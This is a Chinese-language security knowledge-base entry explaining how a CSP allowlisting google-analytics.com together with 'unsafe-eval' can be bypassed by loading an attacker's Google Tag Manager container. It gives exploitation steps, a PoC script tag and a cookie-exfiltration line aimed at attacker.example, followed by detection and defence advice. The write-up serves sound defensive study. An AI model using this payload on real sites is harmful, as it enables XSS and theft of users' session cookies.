---
id: web-generic-xss-csp-allowlist-google-analytics-gtm-custom-js
title: CSP 白名单放行 google-analytics.com 且含 unsafe-eval：用 Google Tag Manager 自定义 JavaScript 变量托管任意 JS，经 gtm/js 外链加载执行
type: scenario
domain: web
path: web/generic/xss
technique: csp-allowlist-google-analytics-gtm-custom-js
tags:
- xss
- csp
- csp-bypass
- allowlist
- google-analytics
- gtm
- custom-javascript
- unsafe-eval
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T15:47:57+08:00'
  notes: 已对照原文与图 02/03 核对：CSP script-src 含 unsafe-eval 并放行 www.google-analytics.com 时，用 GTM 自定义 JavaScript 变量（function test(){return alert('here');}，标签 TEST1）+ <script src=https://www.google-analytics.com/gtm/js?id=GTM-PJF5W64> 执行任意 JS，截图弹 here；原理/触发条件/PoC 一致；无 CVE、无版本；dedup top 候选为 google.com JSONP callback 反射，非同链。
url: /docs/web/generic/xss/web-generic-xss-csp-allowlist-google-analytics-gtm-custom-js/
draft: false
kb_aliases:
- CSP 白名单 Google Analytics 绕过
- GTM 自定义 JavaScript CSP bypass
- google-analytics.com/gtm/js
- 可控静态资源绕 CSP
- 白名单统计域托管 JS
---

## 一句话结论

当页面 CSP 的 `script-src` 放行了 `https://www.google-analytics.com` 且包含 `'unsafe-eval'` 时，攻击者可以在自己的 Google Tag Manager（GTM）容器里配置"自定义 JavaScript"变量（如 `function test() { return alert('here'); }` 并绑上标签），再在注入点放入 `<script src="https://www.google-analytics.com/gtm/js?id=GTM-XXXX"></script>`：白名单域托管的 GTM 脚本会执行攻击者自定义的 JS，弹窗成功（原文截图），随后可换成读取 cookie 外带，绕过 CSP。

## 原理

- **CSP 允许列表把整域当可信脚本源**：`script-src ... https://www.google-analytics.com` 使来自该域的脚本一律可加载执行；GTM 的容器脚本就托管在 `www.google-analytics.com/gtm/js?id=GTM-XXXX`。
- **GTM 允许容器所有者自定义 JavaScript**：在 GTM 的"变量配置"中可选"变量类型 = 自定义JavaScript"，写入任意 JS 函数（原文截图：`function test() { return alert('here'); }`，并将变量关联到一个标签），容器加载时会执行这些自定义代码。攻击者可自由创建自己的 GTM 容器与容器 ID。
- **'unsafe-eval' 的作用**：GTM 运行时对自定义 JS 变量以 eval/Function 方式求值执行，CSP 必须含 `'unsafe-eval'` 才不会被拦（原文案例 CSP 正是 `default-src 'self'; script-src 'unsafe-eval' https://www.google-analytics.com`）。
- **为什么构成绕过**：CSP 只按脚本来源放行，无法约束 Google 托管内容里的用户自定义代码；于是白名单域成为"攻击者可控的脚本宿主"。原文案例（HackMD/codimd 的 CSP）注入后截图弹窗显示 `here`，证明任意 JS 已执行。
- **推广**：任何在 CSP 白名单内、且允许用户自定义/托管脚本内容的第三方静态资源域（统计、埋点、CDN 用户区、对象存储等）都可能成为同类入口。

## 触发条件

- CSP `script-src` 白名单放行一个允许用户自托管/自定义 JS 的第三方域（原文为 `https://www.google-analytics.com`，GTM 容器入口）；
- CSP 包含 `'unsafe-eval'`；
- 页面存在 HTML 注入点，可插入 `<script src=...>`；
- 攻击者能创建自己的 GTM 容器并配置自定义 JavaScript 变量/标签使其在容器加载时执行。

## 利用步骤

1. 读 CSP 头：确认白名单域为 `www.google-analytics.com`（或其它可控静态资源域）且含 `'unsafe-eval'`；
2. 登录自己的 Google Tag Manager，新建容器（得到 `GTM-XXXX`）；在"变量"中新建类型为"自定义JavaScript"的变量，写入 payload（如 `function(){ return alert('here'); }` 或读取 cookie 外带的表达式），并新建标签引用该变量、设置触发时机（如所有页面）；
3. 在目标页面注入 `<script src="https://www.google-analytics.com/gtm/js?id=GTM-XXXX"></script>`；
4. 浏览器加载该白名单脚本，GTM 运行自定义 JS，弹窗 `here` 即验证成功；改为 `location.href='//attacker.example/?'+document.cookie` 等即完成数据外带。
5. 实战中需按目标 CSP 校验容器 ID 是否被记入白名单 URL 正则/路径限制（原文为整域放行）。

## PoC

目标 CSP（原文示例）：

```text
Content-Security-Policy: default-src 'self'; script-src 'unsafe-eval' https://www.google-analytics.com
```

注入：

```html
<script src="https://www.google-analytics.com/gtm/js?id=GTM-PJF5W64"></script>
```

GTM 自定义 JavaScript 变量（原文截图内容，变量名 `test`，关联标签 `TEST1`）：

```javascript
function test() {
  return alert('here');
}
```

## 变体与关联

- 变体：除 GTM 外，其它在白名单内、允许用户上传或配置 JS 的统计/广告/对象存储域（如自定义脚本托管的 CDN 用户区）可作同思路的"可控静态资源"。
- 关联：[[web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback]]（同为 Google 白名单域被当作执行原语，走 JSONP callback）、[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（白名单域旧库 DOM XSS gadget）、[[web-generic-xss-csp-self-uploaded-js-same-origin-script]]（同源上传 JS 绕过 self）。
- 边界：CSP 不含 `'unsafe-eval'`、白名单精确到固定脚本路径或带 SRI、Google 侧限制新容器/禁用自定义 JS 变量、页面无注入点时不成立。

## 检测与防御

- 防御：CSP 不允许整域通配第三方统计/广告域，精确到必需的脚本路径并用 SRI/hash，优先 nonce + `'strict-dynamic'`；关闭 `'unsafe-eval'`；审计白名单中允许用户自托管内容的域名。
- 检测：CSP 违规报告/代理日志中出现异常的 `google-analytics.com/gtm/js?id=`（非站点自身容器 ID）请求；页面注入参数中出现 `<script src=` 指向白名单域；关注 CSP 中 `'unsafe-eval'` 与通配第三方域的组合。
- 防御补充：对注入点做 HTML 转义；Cookie 加 HttpOnly/SameSite 降低外带收益。
